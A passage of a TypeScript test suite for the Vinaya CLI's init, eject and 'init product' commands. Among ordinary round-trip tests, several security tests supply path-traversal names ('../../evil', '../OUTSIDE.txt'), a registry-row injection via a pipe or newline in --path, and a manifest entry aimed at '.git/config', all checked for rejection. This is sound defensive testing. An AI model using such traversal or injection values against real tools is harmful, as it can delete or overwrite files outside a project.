  it('ordinary adopter: byte-for-byte the published shape, with no build guard', () => {
    const body = commitMsgBody(null)
    expect(body).toContain('npx --yes -p @attalabs/vinaya@')
    expect(body).toContain('commit-msg "$1" "$2"')
    expect(body).not.toContain('node ')
    expect(body).not.toContain('if [ ! -f')
  })

  it('does not pass --local — a commit-msg hook has no diff and no requiresOpenPr check to skip', () => {
    for (const body of [commitMsgBody(null), commitMsgBody(VENDORED)]) {
      expect(body).not.toContain('--local')
      expect(body).not.toContain('check ')
    }
  })
})

describe('round-trip: init then eject returns the repo to pre-init state', () => {
  it('clean fixture: filesystem is identical before init and after eject', async () => {
    const before = snapshot(root)
    await runInit(['--yes'], makeDeps())
    expect(snapshot(root)).not.toEqual(before) // init changed things
    const out = await captureStdout(() => runEject(['--yes'], ejectDeps()))
    // eject restored the whole tree, the agents' hook files and the Codex folder included.
    expect(snapshot(root)).toEqual(before)
    for (const p of MERGED_HOOK_FILES) expect(existsSync(join(root, p))).toBe(false)
    expect(existsSync(join(root, '.codex'))).toBe(false)
    // labels reported for manual removal, never auto-deleted
    expect(out).toContain('gh label delete vinaya/tier:0')
  })

  it('scaffold-folder placeholders (task 8): init creates both, eject removes both exactly', async () => {
    await runInit(['--yes'], makeDeps())
    expect(existsSync(join(root, CHECKS_FOLDER_PLACEHOLDER_PATH))).toBe(true)
    expect(existsSync(join(root, ROLES_FOLDER_PLACEHOLDER_PATH))).toBe(true)

    await runEject(['--yes'], ejectDeps())
    expect(existsSync(join(root, CHECKS_FOLDER_PLACEHOLDER_PATH))).toBe(false)
    expect(existsSync(join(root, ROLES_FOLDER_PLACEHOLDER_PATH))).toBe(false)
  })

  it('fixture with adopter lines in a hook: eject strips only the vinaya block', async () => {
    mkdirSync(join(root, '.husky'), { recursive: true })
    writeFileSync(join(root, '.husky/pre-commit'), '#!/usr/bin/env sh\nnpm run lint\n')
    const before = snapshot(root)

    await runInit(['--yes'], makeDeps())
    await runEject(['--yes'], ejectDeps())

    // their hook + line survive; no vinaya block remains
    const hook = readFileSync(join(root, '.husky/pre-commit'), 'utf-8')
    expect(hook).toContain('npm run lint')
    expect(hook).not.toContain('vinaya:managed')
    // everything else restored, the merged hook files included
    expect(snapshot(root)).toEqual(before)
  })

  it('adopter hook files with their own settings and hooks come back byte for byte, for both agents', async () => {
    const own = { type: 'command', command: './scripts/my-own-hook.sh' }
    const claude = `${JSON.stringify({ permissions: { allow: ['Bash(ls:*)'] }, hooks: { Stop: [{ hooks: [own] }] } }, null, 2)}\n`
    const codex = `${JSON.stringify({ hooks: { PreToolUse: [{ matcher: 'Bash', hooks: [own] }] } }, null, 2)}\n`
    mkdirSync(join(root, '.claude'), { recursive: true })
    mkdirSync(join(root, '.codex'), { recursive: true })
    writeFileSync(join(root, CLAUDE_SETTINGS_PATH), claude)
    writeFileSync(join(root, CODEX_HOOKS_PATH), codex)
    const before = snapshot(root)

    await runInit(['--yes'], makeDeps())
    expect(readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8')).not.toBe(claude)
    await runEject(['--yes'], ejectDeps())

    expect(snapshot(root)).toEqual(before)
    expect(readFileSync(join(root, CLAUDE_SETTINGS_PATH), 'utf-8')).toBe(claude)
    expect(readFileSync(join(root, CODEX_HOOKS_PATH), 'utf-8')).toBe(codex)
  })

  it('a dry run and a declined confirmation change nothing and show the hook file edits', async () => {
    mkdirSync(join(root, '.claude'), { recursive: true })
    writeFileSync(join(root, CLAUDE_SETTINGS_PATH), `${JSON.stringify({ env: { A: '1' } })}\n`)
    await runInit(['--yes'], makeDeps())
    const installed = snapshot(root)

    const dry = await captureStdout(() => runEject(['--dry-run'], ejectDeps()))
    expect(snapshot(root)).toEqual(installed)
    expect(dry).toContain(`~ remove Vinaya's hooks from ${CLAUDE_SETTINGS_PATH}`)
    expect(dry).toContain(`- delete ${CODEX_HOOKS_PATH}`)
    expect(dry).toContain('- delete .codex/')

    const declined = await captureStdout(() => runEject([], ejectDeps({ confirm: async () => false })))
    expect(snapshot(root)).toEqual(installed)
    expect(declined).toContain(`~ remove Vinaya's hooks from ${CLAUDE_SETTINGS_PATH}`)
  })

  it('names a hook file that is not a JSON object and leaves it as it is', async () => {
    mkdirSync(join(root, '.codex'), { recursive: true })
    writeFileSync(join(root, CODEX_HOOKS_PATH), '')
    await runInit(['--yes'], makeDeps()) // refuses to merge into it, installs the rest
    const out = await captureStdout(() => runEject(['--yes'], ejectDeps()))
    expect(readFileSync(join(root, CODEX_HOOKS_PATH), 'utf-8')).toBe('')
    expect(out).toContain(`keep   ${CODEX_HOOKS_PATH} unchanged`)
  })

  it('a settings file an older install recorded whole is edited, keeping the adopter keys', async () => {
    await runInit(['--yes'], makeDeps())
    const path = join(root, CLAUDE_SETTINGS_PATH)
    const settings = JSON.parse(readFileSync(path, 'utf-8')) as Record<string, unknown>
    writeFileSync(path, `${JSON.stringify({ ...settings, env: { KEEP: '1' } }, null, 2)}\n`)
    const configPath = join(root, CONFIG_PATH)
    const config = JSON.parse(readFileSync(configPath, 'utf-8')) as { managed: { files: string[] } }
    config.managed.files.push(CLAUDE_SETTINGS_PATH)
    writeFileSync(configPath, JSON.stringify(config))

    await runEject(['--yes'], ejectDeps())
    expect(JSON.parse(readFileSync(path, 'utf-8'))).toEqual({ env: { KEEP: '1' } })
  })

  it('eject is a no-op on an untouched repo', async () => {
    const before = snapshot(root)
    const rc = await runEject(['--yes'], ejectDeps())
    expect(rc).toBe(0)
    expect(snapshot(root)).toEqual(before)
  })

  it('eject refuses when the manifest is missing/corrupt (never a destructive guess)', async () => {
    // vinaya.config.json present but no `managed` manifest
    writeFileSync(
      join(root, CONFIG_PATH),
      JSON.stringify({ rings: { ring1_forgeWriteInterception: false, ring2_asyncAudits: false } })
    )
    const rc = await runEject(['--yes'], ejectDeps())
    expect(rc).toBe(1)
    // did not delete the file it could not prove ownership of
    expect(existsSync(join(root, CONFIG_PATH))).toBe(true)
  })
})

describe('vinaya init product', () => {
  it('refuses before init, then writes a .vinaya/projects.md row and nothing else', async () => {
    // before init
    const rcBefore = await runInitProduct(['mobile'], makeDeps())
    expect(rcBefore).toBe(1)

    await runInit(['--yes'], makeDeps())
    const treeAfterInit = snapshot(root)
    const labelsAfterInit = [...createdLabels]
    createdLabels = [] // isolate what `init product` creates

    const rc = await runInitProduct(['mobile', '--path', 'apps/mobile', '--yes'], makeDeps())
    expect(rc).toBe(0)
    // No forge op at all (#72). The `project:<name>` label is gone: project is
    // a field, not a label, so it created something no shipped consumer read.
    expect(createdLabels).toEqual([])
    expect(existsSync(join(root, 'governance'))).toBe(false)
    // the registry row IS a new local file, so the tree grows by exactly
    // `.vinaya/projects.md` — it is deliberately not tracked in the managed
    // manifest (adopter-declared data, not vinaya-owned scaffolding).
    const treeAfterProduct = snapshot(root)
    const newPaths = [...treeAfterProduct.keys()].filter((p) => !treeAfterInit.has(p))
    expect(newPaths).toEqual(['.vinaya/projects.md'])
    const registry = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    expect(registry).toContain('| mobile | `apps/mobile` | `apps/mobile/specs/` |')
    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    // `init`'s own labels survive untouched; `init product` adds none.
    expect(cfg.managed.labels).toEqual(labelsAfterInit)
    expect(cfg.managed.labels).not.toContain('project:mobile')
    expect(cfg.managed.files).not.toContain('.vinaya/projects.md')
  })

  it('works with no GitHub remote at all — the registry row is a pure local write', async () => {
    await runInit(['--yes'], makeDeps())
    createdLabels = []

    // Previously this warned and skipped the label; with no forge op left
    // there is nothing to skip, and the command simply succeeds.
    const rc = await runInitProduct(
      ['mobile', '--path', 'apps/mobile', '--yes'],
      makeDeps({ detectRepo: async () => ({ repoRoot: root, owner: '', repo: '' }) })
    )
    expect(rc).toBe(0)
    expect(createdLabels).toEqual([])
    expect(readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')).toContain('| mobile |')
  })

  it('re-running init product for the same name is idempotent (no duplicate row)', async () => {
    await runInit(['--yes'], makeDeps())
    await runInitProduct(['mobile', '--path', 'apps/mobile', '--yes'], makeDeps())
    const rc = await runInitProduct(['mobile', '--path', 'apps/mobile', '--yes'], makeDeps())
    expect(rc).toBe(0)
    const registry = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    const rows = registry.split('\n').filter((l) => l.trim().startsWith('| mobile |'))
    expect(rows).toHaveLength(1)
  })

  it('appends a second row for a second product without disturbing the first', async () => {
    await runInit(['--yes'], makeDeps())
    await runInitProduct(['mobile', '--path', 'apps/mobile', '--yes'], makeDeps())
    await runInitProduct(['web', '--path', 'apps/web', '--yes'], makeDeps())
    const registry = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    expect(registry).toContain('| mobile | `apps/mobile` |')
    expect(registry).toContain('| web | `apps/web` |')
  })

  it('rejects a product name with path traversal, creating nothing (security finding 2)', async () => {
    await runInit(['--yes'], makeDeps())
    const before = snapshot(root)
    createdLabels = []
    for (const bad of ['../../evil', 'a/b', '..', 'Mobile', 'has space']) {
      const rc = await runInitProduct([bad, '--yes'], makeDeps())
      expect(rc).toBe(2)
    }
    expect(snapshot(root)).toEqual(before)
    expect(createdLabels).toEqual([]) // no label leaked for a bad name
  })

  it('rejects a --path containing a pipe or newline, writing nothing to the registry (review finding 1)', async () => {
    await runInit(['--yes'], makeDeps())
    const before = snapshot(root)
    createdLabels = []
    for (const bad of ['apps/evil | injected | row', 'apps/evil\nrow']) {
      const rc = await runInitProduct(['mobile', '--path', bad, '--yes'], makeDeps())
      expect(rc).toBe(2)
    }
    expect(snapshot(root)).toEqual(before)
    expect(createdLabels).toEqual([])
  })

  it('rejects a --path containing a backtick, naming it in the refusal, writing nothing (Issue #181)', async () => {
    await runInit(['--yes'], makeDeps())
    const before = snapshot(root)
    createdLabels = []
    const errors: string[] = []
    const origError = console.error
    console.error = (msg: string) => errors.push(msg)
    try {
      const rc = await runInitProduct(['mobile', '--path', 'apps/we`b', '--yes'], makeDeps())
      expect(rc).toBe(2)
    } finally {
      console.error = origError
    }
    expect(errors.join('\n')).toContain('backtick')
    expect(snapshot(root)).toEqual(before)
    expect(createdLabels).toEqual([])
  })

  it('round-trips an accepted --path verbatim through the registry parser (Issue #181)', async () => {
    await runInit(['--yes'], makeDeps())
    createdLabels = []
    const rc = await runInitProduct(['mobile', '--path', 'apps/mobile', '--yes'], makeDeps())
    expect(rc).toBe(0)
    const registry = readFileSync(join(root, '.vinaya/projects.md'), 'utf-8')
    const [project] = parseRegistry(registry)
    expect(project?.name).toBe('mobile')
    expect(project?.path).toBe('apps/mobile')
    expect(project?.specsPath).toBe('apps/mobile/specs/')
  })
})

describe('a question nobody answers', () => {
  async function run(command: () => Promise<number>): Promise<{ rc: number; err: string }> {
    const original = process.stderr.write.bind(process.stderr)
    let err = ''
    process.stderr.write = ((chunk: string) => {
      err += chunk
      return true
    }) as typeof process.stderr.write
    let rc = -1
    try {
      await captureStdout(async () => {
        rc = await command()
      })
    } finally {
      process.stderr.write = original
    }
    return { rc, err }
  }

  const commands: Array<[string, boolean, (answer: boolean | null) => Promise<number>]> = [
    ['init', false, (answer) => runInit([], makeDeps({ confirm: async () => answer }))],
    ['init product', true, (answer) => runInitProduct(['mobile'], makeDeps({ confirm: async () => answer }))],
    ['eject', true, (answer) => runEject([], ejectDeps({ confirm: async () => answer }))]
  ]

  for (const [name, needsInstall, command] of commands) {
    it(`${name} changes no file, exits 1 and names --yes; a declined one still exits 0`, async () => {
      if (needsInstall) await captureStdout(() => runInit(['--yes'], makeDeps()))
      const before = snapshot(root)

      const unanswered = await run(() => command(null))
      expect(unanswered.rc).toBe(1)
      expect(unanswered.err).toContain('Nobody answered')
      expect(unanswered.err).toContain('`--yes`')
      expect(snapshot(root)).toEqual(before)

      const declined = await run(() => command(false))
      expect(declined.rc).toBe(0)
      expect(declined.err).not.toContain('Nobody answered')
      expect(snapshot(root)).toEqual(before)
    })
  }
})

describe('eject path-traversal safety (security finding 1)', () => {
  it('refuses a hostile manifest (`..` path) and deletes nothing outside the repo', async () => {
    // OUTSIDE.txt lives one dir above the repo root; a hostile manifest tries to reach it.
    const parent = join(tmpdir(), `vinaya-esc-${Date.now()}-${Math.random().toString(36).slice(2)}`)
    mkdirSync(join(parent, 'repo'), { recursive: true })
    const localRoot = join(parent, 'repo')
    const outside = join(parent, 'OUTSIDE.txt')
    writeFileSync(outside, 'must survive')
    // A `..` path fails the schema refinement → readManifest sees it as corrupt → orphan refuse.
    writeFileSync(
      join(localRoot, 'vinaya.config.json'),
      JSON.stringify({ managed: { version: 1, files: ['../OUTSIDE.txt'], blocks: [], labels: [] } })
    )
    const rc = await runEject(['--yes'], {
      detectRepo: async () => ({ repoRoot: localRoot, owner: 'acme', repo: 'widget' }),
      readHooksPath: async () => null,
      unsetHooksPath: async () => {},
      confirm: async () => true
    })
    expect(rc).toBe(1)
    expect(existsSync(outside)).toBe(true) // never deleted
    rmSync(parent, { recursive: true, force: true })
  })
})

describe('partial-failure ownership recording (review finding 3)', () => {
  it('persists the files+blocks manifest before labels, so a label-create failure cannot orphan files', async () => {
    const throwing: LabelGateway = {
      async exists() {
        return false
      },
      async create() {
        throw new Error('gh rate limit')
      }
    }
    let rc = -1
    await captureStdout(async () => {
      rc = await runInit(['--yes'], makeDeps({ labelGateway: () => throwing }))
    })
    // A label-create failure is a warning, not a crash — every other artifact
    // already applied, so the command still finishes with exit 0.
    expect(rc).toBe(0)
    // files were written AND recorded despite the label failure
    expect(existsSync(join(root, CHECKS_WORKFLOW_PATH))).toBe(true)
    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(cfg.managed.files).toContain(CHECKS_WORKFLOW_PATH)
    // → eject can now clean up (no orphan half-state)
    const before = snapshot(root)
    await runEject(['--yes'], ejectDeps())
    expect(snapshot(root)).not.toEqual(before)
    expect(existsSync(join(root, CHECKS_WORKFLOW_PATH))).toBe(false)
  })

  it('warns with the specific label name and the gateway failure reason, and continues to the next label', async () => {
    const flaky: LabelGateway = {
      async exists() {
        return false
      },
      async create(name) {
        if (name.endsWith('tier:0')) throw new Error('HTTP 404: Not Found')
        createdLabels.push(name)
      }
    }
    const originalWarn = console.warn
    const warnings: string[] = []
    console.warn = ((...args: unknown[]) => {
      warnings.push(args.join(' '))
    }) as typeof console.warn
    let rc = -1
    try {
      await captureStdout(async () => {
        rc = await runInit(['--yes'], makeDeps({ labelGateway: () => flaky }))
      })
    } finally {
      console.warn = originalWarn
    }
    expect(rc).toBe(0)
    expect(warnings.some((w) => w.includes('tier:0') && w.includes('HTTP 404: Not Found'))).toBe(true)
    // every other label still gets created — one failure doesn't stop the loop
    expect(createdLabels.length).toBeGreaterThan(0)
  })
})

describe('adopter-declared CI setup (ci.setup)', () => {
  const base = {
    owner: 'acme',
    repo: 'widget',
    hookDir: '.husky' as const,
    selfHost: null,
    agents: new Set<AgentVendor>()
  }
  const CUSTOM_CHECK_EXECUTING = [CHECKS_WORKFLOW_PATH]

  function workflowContent(ciSetup: string | null, path: string): string {
    const op = buildInitOps({ ...base, ciSetup }).find((o) => o.kind === 'create-file' && o.path === path)
    if (op?.kind !== 'create-file') throw new Error(`no create-file op for ${path}`)
    return op.content
  }

  it('emits the step only where adopter-authored custom checks execute', () => {
    for (const path of CUSTOM_CHECK_EXECUTING) {
      const content = workflowContent('npm ci', path)
      expect(content).toContain('- name: Adopter CI setup')
      expect(content).toContain('          npm ci')
      // preparation must precede execution — the step exists so the check
      // runner finds the adopter's code already installed
      expect(content.indexOf('Adopter CI setup')).toBeLessThan(content.indexOf(PUBLISHED_PROGRAM('check')))
    }
    expect(workflowContent('npm ci', REVIEW_WORKFLOW_PATH)).not.toContain('Adopter CI setup')
    expect(workflowContent('npm ci', REVIEW_VERDICT_WORKFLOW_PATH)).not.toContain('Adopter CI setup')
  })

  it('never emits the step in the archivist workflow — archive/audit spawn no adopter checks', () => {
    expect(workflowContent('npm ci', ARCHIVIST_WORKFLOW_PATH)).not.toContain('Adopter CI setup')
  })

  it('emits nothing when undeclared — no trace of the feature in any workflow', () => {
    for (const path of [
      ...CUSTOM_CHECK_EXECUTING,
      REVIEW_WORKFLOW_PATH,
      REVIEW_VERDICT_WORKFLOW_PATH,
      ARCHIVIST_WORKFLOW_PATH
    ]) {
      const content = workflowContent(null, path)
      expect(content).not.toContain('Adopter CI setup')
      expect(content).not.toContain('ci.setup')
    }
  })

  it('a first line carrying extra leading whitespace cannot break the block scalar (reviewer finding)', () => {
    // YAML derives a `|` scalar's indentation from its first non-empty
    // line; without normalization, `"  a\nb"` would set it to 12 and the
    // 10-column `b` line would de-dent out of the scalar, producing an
    // invalid workflow. trimStart() pins the reference to column 10.
    const content = workflowContent('  npm ci\necho done', CHECKS_WORKFLOW_PATH)
    expect(content).toContain('          npm ci\n          echo done')
    expect(content).not.toContain('            npm ci')
  })

  it('multi-command values chained with && land verbatim on one run line', () => {
    const cmd = 'npm install -g bun && bun install --frozen-lockfile --ignore-scripts'
    const content = workflowContent(cmd, CHECKS_WORKFLOW_PATH)
    expect(content).toContain(`          ${cmd}`)
  })

  it('runInit reads ci.setup from a pre-existing repo-root config and writes it into the generated workflow', async () => {
    // The non-greenfield adopter path: the config exists (foreign, refused as
    // a write target) and already declares ci.setup — generation must honor
    // it even though init will not touch the file itself.
    writeFileSync(
      join(root, CONFIG_PATH),
      `${JSON.stringify({ checks: {}, ci: { setup: 'npm ci' } }, null, 2)}\n`,
      'utf-8'
    )
    const rc = await runInit(['--yes'], makeDeps())
    expect(rc).toBe(0)
    const workflow = readFileSync(join(root, CHECKS_WORKFLOW_PATH), 'utf-8')
    expect(workflow).toContain('- name: Adopter CI setup')
    expect(workflow).toContain('          npm ci')
  })
})

describe('vinaya eject — raw git hooks inside a linked worktree', () => {
  function git(cwd: string, args: string[]): string {
    return execFileSync('git', args, { cwd, encoding: 'utf8' }).trim()
  }

  /**
   * Mirrors `upgrade.test.ts`'s linked-worktree test for the eject side (#68).
   *
   * The defect it pins: hooks are never per-worktree, so a `.git/hooks/*`
   * managed block's real home is the MAIN checkout's shared hooks directory.
   * From a linked worktree that path is legitimately outside the worktree's
   * `repoRoot`.
   *
   * `planEject`'s old `containedAbs` guard did NOT reject it — that account is
   * wrong and this test is the reason to state it right. `resolve()` never
   * sees that the worktree's `.git` is a gitlink FILE, so
   * `<repoRoot>/.git/hooks/pre-commit` is textually contained and PASSES. It
   * just names a file that does not exist there, so `planEject` recorded
   * `present: false`, the diff printed `gone (managed block already
   * removed)`, and `eject` exited 0 having stripped nothing while the real
   * hook stayed armed in the shared directory. An escape would have refused
   * the whole run and said so; this reported success — which is why the
   * assertion below is on the hook's CONTENT in the shared dir, not on the
   * exit code.
   */
  it('strips the shared-common-dir hook block when ejecting from a linked worktree', async () => {
    git(root, ['init', '-q', '-b', 'main'])
    git(root, ['config', 'user.email', 'test@example.com'])
    git(root, ['config', 'user.name', 'Test'])
    git(root, ['add', 'README.md'])
    git(root, ['commit', '-q', '-m', 'Chore: initial commit'])

    await runInit(['--yes'], makeDeps({ hookDirFor: () => '.git/hooks' }))
    git(root, ['add', '-A'])
    // --no-verify: the real hook shells to a network-dependent `npx`, which is
    // irrelevant to what this test verifies (eject's own path resolution).
    git(root, ['commit', '-q', '-m', 'Chore: install Vinaya', '--no-verify'])

    const hookPath = join(root, '.git/hooks/pre-commit')
    expect(existsSync(hookPath)).toBe(true)
    expect(readFileSync(hookPath, 'utf-8')).toContain('vinaya')

    const wtRoot = join(tmpdir(), `vinaya-eject-wt-${Date.now()}-${Math.random().toString(36).slice(2)}`)
    git(root, ['worktree', 'add', '-q', wtRoot, '-b', 'task/demo/1'])

    try {
      // The worktree's own `.git` is a gitlink FILE, so a naive join resolves
      // nothing — this is exactly the shape that used to defeat containment.
      expect(statSync(join(wtRoot, '.git')).isFile()).toBe(true)

      let rc = -1
      await captureStdout(async () => {
        rc = await runEject(
          ['--yes'],
          ejectDeps({ detectRepo: async () => ({ repoRoot: wtRoot, owner: 'acme', repo: 'widget' }) })
        )
      })
      expect(rc).toBe(0)

      // The load-bearing assertion: the hook in the SHARED common dir is gone.
      // Before the fix this file survived eject with its managed block intact.
      expect(existsSync(hookPath) && readFileSync(hookPath, 'utf-8').includes('vinaya')).toBe(false)
    } finally {
      git(root, ['worktree', 'remove', '--force', wtRoot])
      rmSync(wtRoot, { recursive: true, force: true })
    }
  })

  it('refuses to eject rather than partially strip when a block path escapes its bounds', async () => {
    git(root, ['init', '-q', '-b', 'main'])
    git(root, ['config', 'user.email', 'test@example.com'])
    git(root, ['config', 'user.name', 'Test'])
    await runInit(['--yes'], makeDeps({ hookDirFor: () => '.git/hooks' }))

    // A `.git/`-prefixed block outside `hooks/` — no managed block has any
    // business there, and the old repoRoot-based rule would have accepted it
    // in a primary checkout, where `<repoRoot>/.git` IS the common dir.
    const config = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    config.managed.blocks.push({ path: '.git/config', marker: 'evil', comment: 'hash' })
    writeFileSync(join(root, CONFIG_PATH), JSON.stringify(config, null, 2), 'utf-8')

    let rc = -1
    await captureStdout(async () => {
      rc = await runEject(['--yes'], ejectDeps())
    })
    expect(rc).toBe(1)
    // Refusal is whole-run: nothing was removed, not even the legitimate rows.
    expect(existsSync(join(root, CONFIG_PATH))).toBe(true)
  })
})

// task 5 (#152) — wiring the three agent-vendor emitters (tasks 2/3/4) into
// init/upgrade/eject/doctor via `--agents` + the persisted `managed.agents`
// selection.
describe('--agents flag parsing', () => {
  it('defaults to all three vendors when the flag is absent', () => {
    const result = parseAgentsFlag([])
    expect(result).toEqual({ ok: true, agents: new Set(AGENT_VENDORS) })
  })

  it('--agents=all is the same as the default', () => {
    expect(parseAgentsFlag(['--agents=all'])).toEqual({ ok: true, agents: new Set(AGENT_VENDORS) })
  })

  it('--agents=none selects nothing', () => {
    expect(parseAgentsFlag(['--agents=none'])).toEqual({ ok: true, agents: new Set() })
  })

  it('--agents=claude,gemini selects exactly the named vendors, trimming whitespace', () => {
    expect(parseAgentsFlag(['--agents= claude , gemini '])).toEqual({
      ok: true,
      agents: new Set(['claude', 'gemini'])
    })
  })

  it('--agents=claude selects exactly that one vendor', () => {
    expect(parseAgentsFlag(['--agents=claude'])).toEqual({ ok: true, agents: new Set(['claude']) })
  })

  it('rejects an unknown vendor name, naming it and the valid values', () => {
    const result = parseAgentsFlag(['--agents=claude,bogus'])
    expect(result.ok).toBe(false)
    if (result.ok) throw new Error('expected refusal')
    expect(result.error).toContain('bogus')
    expect(result.error).toContain('skills, claude, gemini')
  })
})

describe('vinaya init --agents narrowing', () => {
  it('--agents=claude installs the Claude Code command AND the Stop hook, and persists the selection', async () => {
    const rc = await runInit(['--yes', '--agents=claude'], makeDeps())
    expect(rc).toBe(0)
    expect(existsSync(join(root, CLAUDE_COMMAND_PATH))).toBe(true)
    expect(existsSync(join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH))).toBe(true)
    expect(existsSync(join(root, CLAUDE_SETTINGS_PATH))).toBe(true)
    expect(existsSync(join(root, GEMINI_COMMAND_PATH))).toBe(false)
    expect(existsSync(join(root, '.agents/skills'))).toBe(false)
    expect(existsSync(join(root, agentSkillPath('developer', 'claude')))).toBe(true)

    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(cfg.managed.agents).toEqual(['claude'])
    expect(cfg.managed.files).toContain(CLAUDE_COMMAND_PATH)
    expect(cfg.managed.files).toContain(agentSkillPath('developer', 'claude'))
    expect(cfg.managed.files).not.toContain(CLAUDE_SETTINGS_PATH)
    expect(cfg.managed.blocks.some((b: { path: string }) => b.path === CLAUDE_STOP_HOOK_SCRIPT_PATH)).toBe(true)
    expect(cfg.managed.files).not.toContain(GEMINI_COMMAND_PATH)
    // The Codex hooks file belongs to the skills entry point, not to Claude Code.
    expect(existsSync(join(root, CODEX_HOOKS_PATH))).toBe(false)
  })

  it('--agents=skills installs the portable .agents/skills/ role skills only — no Claude skills, no command', async () => {
    let rc = -1
    const out = await captureStdout(async () => {
      rc = await runInit(['--yes', '--agents=skills'], makeDeps())
    })
    expect(rc).toBe(0)
    // Codex reads the skills entry point natively, so it gets the Log hooks
    // `vinaya-log install codex` writes, and the trust steps that installer prints.
    const codex = readHooks(CODEX_HOOKS_PATH)
    expect(Object.keys(codex.hooks).sort()).toEqual([...CODEX_EVENTS].sort())
    for (const event of CODEX_EVENTS) expect(commandsFor(codex, event)).toEqual([PUBLISHED_CODEX_LOG_HOOK()])
    expect(out).toContain('accept the trust prompt, then review and trust the hooks with /hooks.')
    expect(existsSync(join(root, CLAUDE_SETTINGS_PATH))).toBe(false)
    expect(existsSync(join(root, agentSkillPath('developer', 'agents')))).toBe(true)
    expect(existsSync(join(root, '.claude/skills'))).toBe(false)
    expect(existsSync(join(root, CLAUDE_COMMAND_PATH))).toBe(false)

    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(cfg.managed.agents).toEqual(['skills'])
    expect(cfg.managed.files).toContain(agentSkillPath('developer', 'agents'))
    expect(cfg.managed.files).not.toContain(agentSkillPath('developer', 'claude'))
  })

  it('--agents=none installs none of the three vendor emitters (nor the Stop hook), and persists an empty selection', async () => {
    const rc = await runInit(['--yes', '--agents=none'], makeDeps())
    expect(rc).toBe(0)
    expect(existsSync(join(root, CLAUDE_COMMAND_PATH))).toBe(false)
    expect(existsSync(join(root, CLAUDE_STOP_HOOK_SCRIPT_PATH))).toBe(false)
    expect(existsSync(join(root, CLAUDE_SETTINGS_PATH))).toBe(false)
    expect(existsSync(join(root, CODEX_HOOKS_PATH))).toBe(false)
    expect(existsSync(join(root, GEMINI_COMMAND_PATH))).toBe(false)
    expect(existsSync(join(root, '.agents/skills'))).toBe(false)
    expect(existsSync(join(root, '.claude/skills'))).toBe(false)

    const cfg = JSON.parse(readFileSync(join(root, CONFIG_PATH), 'utf-8'))
    expect(cfg.managed.agents).toEqual([])
  })

  it('refuses an unknown --agents vendor, writing nothing', async () => {
    const before = snapshot(root)
    const rc = await runInit(['--yes', '--agents=bogus'], makeDeps())
    expect(rc).toBe(2)
    expect(snapshot(root)).toEqual(before)
  })
})

describe('vinaya eject removes all three agent-vendor emitters from a full install', () => {
  it('round-trips clean: default --agents=all install then eject leaves the fixture exactly as it started', async () => {
    const before = snapshot(root)
    await runInit(['--yes'], makeDeps())
    expect(existsSync(join(root, CLAUDE_COMMAND_PATH))).toBe(true)
    expect(existsSync(join(root, GEMINI_COMMAND_PATH))).toBe(true)
    const doctrineRoot = resolveDoctrineRoot()
    if (!doctrineRoot) throw new Error('no bundled doctrine found — this test requires the real process doctrine tree')
    const skillPaths = discoverRoleNames(doctrineRoot).flatMap((role) => [
      agentSkillPath(role, 'agents'),
      agentSkillPath(role, 'claude')
    ])
    for (const p of skillPaths) expect(existsSync(join(root, p))).toBe(true)

    await runEject(['--yes'], ejectDeps())

    expect(existsSync(join(root, CLAUDE_COMMAND_PATH))).toBe(false)
    expect(existsSync(join(root, GEMINI_COMMAND_PATH))).toBe(false)
    for (const p of skillPaths) expect(existsSync(join(root, p))).toBe(false)
    expect(snapshot(root)).toEqual(before)
  })
})

// Code review, PR #279: both new onboarding notes below were copy-pasted
// under `group: 'Branch protection (printed, never applied)'` — a literal
// section header (`renderInstallDiff`, lib/ops.ts) neither note is about,
// so they rendered nested under the wrong heading with zero coverage to
// catch it. These tests pin each note's own group, guard the pre-existing
// branch-protection notes stay put, and cover the PATH note's per-vendor
// wording (a gemini-only repo was told about `.claude` files it doesn't
// have while its real affected file went unmentioned).
describe('onboarding notes: correct groups and per-vendor wording (PR #279 review)', () => {
  function opsFor(agents: AgentVendor[]): ReturnType<typeof buildInitOps> {
    return buildInitOps({
      owner: 'acme',
      repo: 'widget',
      hookDir: '.husky',
      selfHost: null,
      ciSetup: null,
      agents: new Set<AgentVendor>(agents)
    })
  }

  function printMessages(agents: AgentVendor[]): { message: string; group: string }[] {
    return opsFor(agents)
      .filter((op) => op.kind === 'print')
      .map((op) => (op.kind === 'print' ? { message: op.message, group: op.group } : { message: '', group: '' }))
  }

  it('the vinaya-on-PATH note has its own group, not "Branch protection"', () => {
    const prints = printMessages(['claude'])
    const pathNote = prints.find((p) => p.message.includes('resolvable on PATH'))
    expect(pathNote).toBeDefined()
    expect(pathNote?.group).toBe('Agent-native commands (printed, never applied)')
    expect(pathNote?.group).not.toBe('Branch protection (printed, never applied)')
  })

  it('the principals note has its own group, not "Branch protection"', () => {
    const prints = printMessages(['claude'])
    const principalsNote = prints.find((p) => p.message.includes('principals'))
    expect(principalsNote).toBeDefined()
    expect(principalsNote?.group).toBe('Review trust (printed, never applied)')
    expect(principalsNote?.group).not.toBe('Branch protection (printed, never applied)')
  })

  it('the pre-existing branch-protection and CODEOWNERS notes still share their own group', () => {
    const prints = printMessages(['claude'])
    const branchNote = prints.find((p) => p.message.includes('branches/main/protection'))
    const codeownersNote = prints.find((p) => p.message.includes('CODEOWNERS'))
    expect(branchNote?.group).toBe('Branch protection (printed, never applied)')
    expect(codeownersNote?.group).toBe('Branch protection (printed, never applied)')
  })

  const note = (word: string): string => printMessages([]).find((p) => p.message.includes(word))?.message ?? ''

  const bodyOf = (text: string): unknown => JSON.parse(text.match(/<<<'(\{[\s\S]*?\})'/)?.[1] ?? 'null')

  const jobName = (path: string, job: string): string | undefined => {
    const op = opsFor([]).find((o) => o.kind === 'create-file' && o.path === path)
    if (op?.kind !== 'create-file') throw new Error(`no generated ${path}`)
    return (parse(op.content) as { jobs: Record<string, { name: string }> }).jobs[job]?.name
  }

  it('the branch protection command sends one nested JSON body requiring the two installed jobs', () => {
